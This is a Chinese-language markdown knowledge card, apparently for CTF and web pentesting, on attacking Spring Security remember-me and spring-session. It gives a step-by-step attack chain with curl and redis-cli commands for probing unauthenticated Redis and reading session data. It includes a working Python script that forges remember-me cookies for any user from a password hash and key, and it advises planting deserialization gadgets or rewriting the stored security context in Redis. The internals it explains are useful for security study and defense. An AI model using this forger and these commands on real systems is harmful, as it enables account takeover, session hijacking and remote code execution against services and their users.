---
title: Spring Security 记住我与会话（RememberMe cookie 伪造 / spring-session 序列化）
categories: ["web"]
topics: ["RememberMe cookie", "TokenBasedRememberMeServices", "persistent_logins", "spring-session", "CookieSerializer", "session 反序列化"]
signals: ["remember-me", "persistent_logins", "SESSION", "springSessionRepositoryFilter", "SPRING_SECURITY_CONTEXT", "JSESSIONID"]
load_when: 目标为 Spring Security 应用且存在记住我 cookie、Redis/Mongo 集中式会话、或会话固定/并发会话控制缺失时
---

# Spring Security 记住我与会话

> **适用版本**：Spring Security 5.x/6.x（5.8 起 remember-me 默认 SHA-256）、Spring Session 2.x/3.x（Redis/Mongo/JDBC）、Spring Boot 2.7–3.x/4.x
> **最后更新**：2026-12-06
> **覆盖**：`TokenBasedRememberMeServices` 签名格式与 cookie 伪造、`PersistentTokenBasedRememberMeServices` 与 `persistent_logins` 表、key 缺失的启动期失败、`DefaultCookieSerializer` 默认值、序列化器差异、会话固定与并发会话控制
> **参考**：Spring Security `AbstractRememberMeServices`/`TokenBasedRememberMeServices`/`JdbcTokenRepositoryImpl` 源码、Spring Session `DefaultCookieSerializer` 源码；会话固定通用原理见 `web-session-fixation.md`

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：登录后响应出现 `remember-me` cookie（Base64 串，解码后含两个 `:`），或会话 cookie 名为 `SESSION`（Spring Session，非容器 `JSESSIONID`）且值是 Base64。第三信号：`/login?remember-me=true` 之类参数。

5 分钟命令清单：

```bash
# 登录并抓 cookie 名/属性
curl -si -c /tmp/cj -d 'username=u&password=p&remember-me=true' http://t/login | grep -i set-cookie
# 解 remember-me：Base64 -> 冒号分段
curl -s -b /tmp/cj http://t/ >/dev/null; grep remember-me /tmp/cj | awk '{print $7}' \
  | python -c "import sys,base64;print(base64.b64decode(sys.stdin.read().strip()+'===').decode())"
# 会话 cookie 是否 Base64 编码的 sessionId
grep SESSION /tmp/cj
# 无 cookie 访问受保护资源看是否被 remember-me 放行（去掉 SESSION 只留 remember-me）
curl -si -H "Cookie: remember-me=<VALUE>" http://t/dashboard | head -5
# 会话固定：登录前后 sessionId 是否变化
curl -si -c /tmp/a http://t/login | grep -i set-cookie
curl -si -b /tmp/a -c /tmp/b -d 'username=u&password=p' http://t/login | grep -i set-cookie
# 并发会话控制是否生效（两处登录，旧会话是否失效）
curl -si -b /tmp/b http://t/dashboard | head -3
```

现象→推断：

| 现象 | 推断 |
| --- | --- |
| `remember-me` 解码为 `user:1700000000:xxxx` | 3 token 老格式，签名 = `md5(user:expiry:password:key)` |
| 解码为 `user:1700000000:SHA-256:64hex` | 4 token 新格式，算法名在 cookie 里，默认 SHA-256 |
| 只留 `remember-me` 就能进 `/dashboard` | remember-me 认证链路生效，cookie 是伪造目标 |
| 报错含 `Cookie contained signature '...' but expected '...'` | 调试日志回显正确签名，可直接采用 |
| cookie 名是 `SESSION` 且值 Base64 | Spring Session + `DefaultCookieSerializer` |
| Redis 里键形如 `spring:session:sessions:<uuid>` | Spring Session Redis 存储，JDK 序列化面 |
| 登录前后 `JSESSIONID` 不变 | 无会话固定保护，可预置会话 |
| 同一账号两次登录旧会话仍有效 | `ConcurrentSessionControl` 未配或 `SessionRegistry` 未收到事件 |

## 核心知识点

### 1. `TokenBasedRememberMeServices`：签名格式与版本差

`AbstractRememberMeServices` 的常量（源码可查）：

```java
public static final String SPRING_SECURITY_REMEMBER_ME_COOKIE_KEY = "remember-me";
public static final String DEFAULT_PARAMETER = "remember-me";
public static final int TWO_WEEKS_S = 1209600;
private String cookieName = SPRING_SECURITY_REMEMBER_ME_COOKIE_KEY;   // 默认 cookie 名
```

签名在 `TokenBasedRememberMeServices.makeTokenSignature` 里：

```java
String data = username + ":" + tokenExpiryTime + ":" + password + ":" + getKey();
new String(Hex.encode(digest.digest(data.getBytes())));   // Hex 小写十六进制
```

- 算法：`DEFAULT_MATCHING_ALGORITHM = RememberMeTokenAlgorithm.SHA256`（5.8+），枚举里保留 `MD5("MD5")`；5.7 及以前默认 MD5。
- password 取 `UserDetails.getPassword()`，即数据库里的密码哈希——所以伪造需要「用户名 + 密码哈希 + key + 未来 expiry」。
- cookie 值：每个 token `URLEncoder.encode(..., UTF_8)` → `:` 连接 → Base64（**去掉尾部 `=`**）。新格式 4 token `username:expiry:algorithmName:signature`（`algorithmName` 为 `MD5` 或 `SHA-256`）；老格式 3 token `username:expiry:signature`，校验用 `matchingAlgorithm`。
- 校验顺序：`decodeCookie`（Base64 失败抛 `InvalidCookieException("Cookie token was not Base64 encoded; value was '...'")`）→ token 数量（3/4）→ `Long.valueOf(expiry)` → 过期判断 → 查用户 → `MessageDigest.isEqual` 比对签名。
- 关键泄露点：debug 日志打印 `"Cookie contained signature '...' but expected '...'"`——**把正确签名直接回显**。

### 2. key 为空：启动期直接失败，不是运行期绕过

`AbstractRememberMeServices` 构造函数与 `afterPropertiesSet` 都做：

```java
Assert.hasLength(key, "key cannot be empty or null");
```

即 `rememberMe().key("")` 会让应用启动失败。运行期的失败路径是 key **不一致**：`RememberMeAuthenticationToken` 携带服务端 key，`RememberMeAuthenticationProvider` 比对，不等则抛 `BadCredentialsException`（措辞以版本为准）。因此 CTF 的现实目标是**猜/泄露 key**：`application.properties`、`actuator/env`、源码默认值（`secret`、`rememberme`）。

### 3. `PersistentTokenBasedRememberMeServices` 与 `persistent_logins`

改用 `series:token` 双令牌，服务端存表（`JdbcTokenRepositoryImpl` 原文）：

```java
CREATE_TABLE_SQL = "create table persistent_logins (username varchar(64) not null, "
  + "series varchar(64) primary key, token varchar(64) not null, last_used timestamp not null)"
DEF_TOKEN_BY_SERIES_SQL = "select username,series,token,last_used from persistent_logins where series = ?"
```

每次自动登录换新 token 并 `update persistent_logins set token = ?, last_used = ? where series = ?`；复用旧 token 触发 `CookieTheftException`（`autoLogin` 捕获后 `cancelCookie` 并抛出）。`setCreateTableOnStartup(true)` 会在 `initDao` 建表。伪造门槛更高：只泄露 series 不够，需同时有 token 或能写表。

### 4. spring-session 的 `DefaultCookieSerializer`

源码默认值（直接对号入座）：`cookieName = "SESSION"`、`useHttpOnlyCookie = true`、`useBase64Encoding = true`、`sameSite = "Lax"`、`cookiePath = null`（取 contextPath，空则 `/`）、`useSecureCookie = null`（取 `request.isSecure()`）、`jvmRoute = null`。Cookie 值是 `Base64(sessionId [+ "." + jvmRoute])`，标准 Base64（非 URL-safe），失败只 debug 返回 null；`validateValue` 拒绝 `<0x21`、`"`、`,`、`;`、`\`、`0x7f` 等字符（防 cookie 注入）。

过滤器 `SessionRepositoryFilter`（bean 名 `springSessionRepositoryFilter`）包住整个请求，使 `request.getSession()` 走仓储实现；Boot 侧入口是 `spring.session.store-type`（Redis/JDBC/Mongo/None）。

### 5. 序列化器差异：JDK 与 JSON

- `JdkSerializationRedisSerializer`：`ObjectInputStream` 反序列化，session 属性全量可含 `Serializable` 对象；攻击者若能写 Redis（弱口令、SSRF 到 6379、未授权 flush），可植入 gadget 链 → RCE。等价于「Redis 就是反序列化入口」。
- `GenericJackson2JsonRedisSerializer`：JSON 带 `@class` 类型 id，反序列化时按类名加载 → 与 Jackson 多态反序列化同风险；`Jackson2JsonRedisSerializer<T>` 指定具体类型时安全面大得多。
- 覆盖点：bean `springSessionDefaultRedisSerializer`；覆盖前后同一份 Redis 数据互相读不出来，这是排查「升级后所有人掉登录态」的第一原因。
- `SPRING_SECURITY_CONTEXT` 是 Security 存入 session 的属性名（`HttpSessionSecurityContextRepository.SPRING_SECURITY_CONTEXT_KEY`）。攻击者能改 Redis 中该字段 → 直接改认证态（前提是序列化格式可控或存在 JDK gadget）。

### 6. 会话固定与并发会话控制

- `SessionFixationProtectionStrategy`（旧策略，认证成功时复制属性到新 session）已被 `changeSessionId` 取代（Servlet 3.1+，Spring Security 5.x/6.x 默认只改 id 不换对象）。显式设为 `none`（`sessionManagement().sessionFixation().none()`）→ 会话固定可打，通用原理见 `web-session-fixation.md`。
- `ConcurrentSessionControlAuthenticationStrategy`：依赖 `SessionRegistry` + `maximumSessions`。绕过点：
  1. 未注册 `HttpSessionEventPublisher` → `SessionRegistry` 收不到 `sessionDestroyed`，旧会话永不释放，数量判断失效（表现为「限制 1 个会话」但实际能开多个）。
  2. 换成 spring-session 后销毁事件由 `SessionRepositoryFilter` 侧产生，容器 listener 收不到 → `SessionRegistry` 不更新。
  3. `maximumSessions(-1)` 表示不限制，改了配置就静默失效。

### 7. Cookie 属性缺失面

`AbstractRememberMeServices.setCookie` 里 `cookie.setHttpOnly(true)` 是硬编码的，但 **`Secure` 取决于 `request.isSecure()`**、`SameSite` 在 remember-me 路径上不设置（Spring Session 的 `DefaultCookieSerializer` 默认 `Lax`）。所以：

- 纯 HTTP 部署 → `remember-me` 无 `Secure`，可被中间人窃取后再利用（无需密码），有效期默认 14 天（`TWO_WEEKS_S`）。

## 攻击链与解题流程

### Step 1 抓取并解析 remember-me cookie

**目的**：确认是 3 token 还是 4 token，拿到 username/expiry/算法。
**命令**：

```bash
curl -si -c /tmp/cj -d 'username=u&password=p&remember-me=true' http://t/login | grep -i set-cookie
python - <<'PY'
import base64, re
raw = open('/tmp/cj').read()
v = re.search(r'remember-me\s+(\S+)', raw).group(1)
v += '=' * (-len(v) % 4)
print(base64.b64decode(v).decode())
PY
```

**失败分支**：cookie 名不是 `remember-me`（自定义）→ 在 `Set-Cookie` 里找形如 `<name>=<base64>` 且解码含 `:` 的项。

### Step 2 试探 key 与校验严格度

**目的**：确定能否离线伪造，还是必须走签名回显/爆破。
**命令**：

```bash
# 改 expiry 但保留签名，看错误信息是否回显 expected 签名
python - <<'PY'
import base64, re, urllib.parse
raw = open('/tmp/cj').read(); v = re.search(r'remember-me\s+(\S+)', raw).group(1)
v += '=' * (-len(v) % 4); toks = base64.b64decode(v).decode().split(':')
toks[1] = '9999999999'
print(base64.b64encode(':'.join(toks).encode()).decode().rstrip('='))
PY
curl -si -H "Cookie: remember-me=<上一步输出>" http://t/dashboard | head -5
```

**失败分支**：无报错、直接回登录页 → 日志未开 debug，转 Step 3 离线爆破/伪造。

### Step 3 离线伪造（有密码哈希 + key 时）

**目的**：生成任意用户、超长有效期的 remember-me。
**命令**：见「工具与脚本模板」脚本一。
**失败分支**：拿不到密码哈希（如用户表只存外部 IdP 主体）→ 改用 Step 4 的持久令牌面或转向会话/反序列化。

### Step 4 转向 spring-session 存储面

**目的**：会话集中在 Redis/Mongo 时，改存储比伪造 cookie 更直接。
**命令**：

```bash
redis-cli -h <host> -p 6379 ping                       # 未授权面
redis-cli -h <host> scan 0 match 'spring:session:*' count 100
redis-cli -h <host> hgetall 'spring:session:sessions:<id>'
```

**失败分支**：需密码或网络不通 → 用 SSRF/gopher 打 `redis://`（参考 `web-ssrf-*` 系列），或改从会话固定入手。

### Step 5 会话固定/并发会话收尾

**目的**：无 cookie 伪造条件时，用会话层缺陷提权或维持访问。
**命令**：

```bash
# 预置 sessionId，诱导受害者登录，再用同一 id 复用
curl -si -c /tmp/v "http://t/login" | grep -i set-cookie
# 认证后 id 是否变化（不变即可固定）
curl -si -b /tmp/v -c /tmp/v2 -d 'username=v&password=v' http://t/login | grep -i set-cookie
# 并发会话限制
curl -si -b /tmp/v2 http://t/dashboard | head -3
```

**失败分支**：id 变化（`changeSessionId` 生效）→ 固定不可用，回到 Step 3/4。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 3 token 老格式伪造 | 5.7 及以前或未升级签名 | `md5(username:expiry:password:key)`，cookie 无算法名 |
| 4 token 新格式伪造 | 5.8+ | `SHA-256(username:expiry:password:key)`，算法名需与 cookie 一致 |
| key 泄露后全量伪造 | key 出现在配置/actuator/env/源码 | 任意 username + 已知密码哈希即可 |
| 正确签名回显 | debug 日志开启 | 错误信息含 `expected '...'`，直接抄 |
| `persistent_logins` 可写 | DB 弱口令/SQLi/只读接口可写 | 插 `series`+`token` 冒充任意用户 |
| `SESSION` Base64 解析 | Spring Session 默认序列化 | 解码得 `<uuid>.<jvmRoute>`，jvmRoute 可枚举节点 |
| Redis 反序列化 | JDK 序列化 + 可写 Redis | 植入 gadget 到 session 属性值或 spring-session 键 |
| `SPRING_SECURITY_CONTEXT` 篡改 | 能写 Redis 且格式已知 | 直接替换认证对象，无需密码 |
| 会话固定 | `sessionFixation().none()` | 预置 id 后受害者登录，id 持续有效 |
| 并发会话控制失效 | 未注册 `HttpSessionEventPublisher` | 旧会话不释放，`maximumSessions` 形同虚设 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.x | 登录、抓 `Set-Cookie` | `-c/-b` 管理 cookie jar |
| Python | 3.10+ | cookie 编解码与离线签名 | 标准库 hashlib/base64 |
| redis-cli | 7.x | 会话存储直读 | `scan` 找 `spring:session:*` |
| jq | 1.7+ | 解析用户/会话 API | 暴露 `series` 时快速定位 |
| Burp Suite | 2024+ | 会话固定与并发控制验证 | 用 Repeater 对比 id 前后 |
| ysoserial | 0.0.6 | JDK 反序列化链验证 | 仅在授权环境，注意版本匹配 |

脚本一：remember-me cookie 生成/伪造（支持 MD5 与 SHA-256）：

```python
import base64, hashlib, sys, time, urllib.parse

def make(username, password_hash, key, expiry=None, alg="SHA-256"):
    expiry = expiry or int(time.time()) + 14 * 24 * 3600
    data = f"{username}:{expiry}:{password_hash}:{key}".encode()
    h = hashlib.sha256(data).hexdigest() if alg == "SHA-256" else hashlib.md5(data).hexdigest()
    toks = [username, str(expiry), alg, h]
    plain = ":".join(urllib.parse.quote(t, safe="") for t in toks)
    return base64.b64encode(plain.encode()).decode().rstrip("=")

if __name__ == "__main__":
    # python remember_forge.py user '<db-password-hash>' '<key>' [expiry] [MD5|SHA-256]
    print(make(sys.argv[1], sys.argv[2], sys.argv[3],
               int(sys.argv[4]) if len(sys.argv) > 4 else None,
               sys.argv[5] if len(sys.argv) > 5 else "SHA-256"))
```

脚本二：会话面批量探测（remember-me / SESSION / 固定）：

```python
import http.client, re, sys, base64

HOST = sys.argv[1]                                  # 127.0.0.1:8080
c = http.client.HTTPConnection(HOST, timeout=8)
c.request("POST", "/login", body="username=u&password=p&remember-me=true",
          headers={"Content-Type": "application/x-www-form-urlencoded"})
r = c.getresponse(); r.read()
for k, v in r.getheaders():
    if k.lower() != "set-cookie":
        continue
    name, val = re.match(r"([^=]+)=([^;]+)", v).groups()
    try:
        dec = base64.b64decode(val + "=" * (-len(val) % 4)).decode()
    except Exception:
        dec = "(not base64)"
    flags = [f for f in ("Secure", "HttpOnly", "SameSite") if f in v]
    print(f"{name:14} len={len(val):4} {dec[:50]!r} {'/'.join(flags) or '-'}")
```

要点：`Set-Cookie` 头需要遍历（同一响应可多次出现）；判断 `SESSION` 是否 Base64 后仍像 uuid；`Secure` 缺失 + HTTP 站点即为可窃取面。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 假设默认是 MD5 | 5.8+ 目标算出的签名永远对不上 | 先解码 cookie 看是否有第 3 段算法名 |
| 忘记 URL 编码 token | 用户名含 `.`/`@` 时签名不匹配 | 按源码先 `URLEncoder.encode` 再 Base64 |
| Base64 未去 padding | 服务端 `decodeCookie` 补 `=`，自己生成时多带了 | 生成端 `rstrip("=")`，读端补齐 |
| 拿明文密码当 password | 签名对不上 | 用 `UserDetails.getPassword()` 即存储的哈希 |
| 假定 key 可为空 | 应用起不来，白找漏洞 | key 为空触发 `Assert.hasLength`，属启动失败 |
| 以为 series 足够伪造 | `CookieTheftException` 或直接失败 | 持久令牌需 series+token 同时匹配 |
| 忽略 `jvmRoute` | 解码值带 `.<node>` 后缀 | 去掉后缀再当 sessionId 用 |
| 混淆 `JSESSIONID` 与 `SESSION` | 用错 cookie 名导致会话不共享 | 看 `Set-Cookie` 名与取值格式（Base64 vs 32hex） |
| 升级后登录态全掉 | 序列化器改动 | 对比 `springSessionDefaultRedisSerializer` |
| 把 Redis 只读当安全 | 读 RDB/SCAN 也能拿到 `SPRING_SECURITY_CONTEXT` | 验证是否 JDK 序列化，能否离线解出属性 |
| 误判并发控制生效 | 两处登录都能用 | 检查 `SessionRegistry` 是否有 `HttpSessionEventPublisher` |
| 忽略 cookie 生命周期 | 会话级 cookie 却以为 14 天 | 看 `Max-Age`/`Expires` 与内部 expiry |

## 进阶方向

- `RememberMeServices` 自定义实现（如 JWT 化）常见错误：验签后不校验账号状态（`userDetailsChecker` 被跳过）。
- `Spring Session` JDBC 存储的 `SPRING_SESSION`/`SPRING_SESSION_ATTRIBUTES` 表，配合 SQLi 直接改会话。
- `SessionRepositoryFilter` 与 `SecurityContextPersistenceFilter`（6.x 为 `SecurityContextHolderFilter`）的顺序对会话固定判定的影响。
- 会话反序列化 gadget 与 `web-hessian-deserialization.md`、`web-jolokia-mbean.md` 的链复用。

## 参考来源

- [Spring Security `AbstractRememberMeServices` 源码](https://github.com/spring-projects/spring-security/blob/main/web/src/main/java/org/springframework/security/web/authentication/rememberme/AbstractRememberMeServices.java)（访问于 2026-12-06）
- [Spring Security `TokenBasedRememberMeServices` 源码](https://github.com/spring-projects/spring-security/blob/main/web/src/main/java/org/springframework/security/web/authentication/rememberme/TokenBasedRememberMeServices.java)（访问于 2026-12-06）
- [Spring Security `JdbcTokenRepositoryImpl` 源码](https://github.com/spring-projects/spring-security/blob/main/web/src/main/java/org/springframework/security/web/authentication/rememberme/JdbcTokenRepositoryImpl.java)（访问于 2026-12-06）
- [Spring Security 参考文档：Remember-Me 认证](https://docs.spring.io/spring-security/reference/servlet/authentication/rememberme.html)（访问于 2026-12-06）
- [Spring Session `DefaultCookieSerializer` 源码](https://github.com/spring-projects/spring-session/blob/main/spring-session-core/src/main/java/org/springframework/session/web/http/DefaultCookieSerializer.java)（访问于 2026-12-06）
- [Spring Session 参考文档：Redis 存储与序列化](https://docs.spring.io/spring-session/reference/configuration/redis.html)（访问于 2026-12-06）
- [Spring Security 参考文档：会话管理](https://docs.spring.io/spring-security/reference/servlet/authentication/session-management.html)（访问于 2026-12-06）
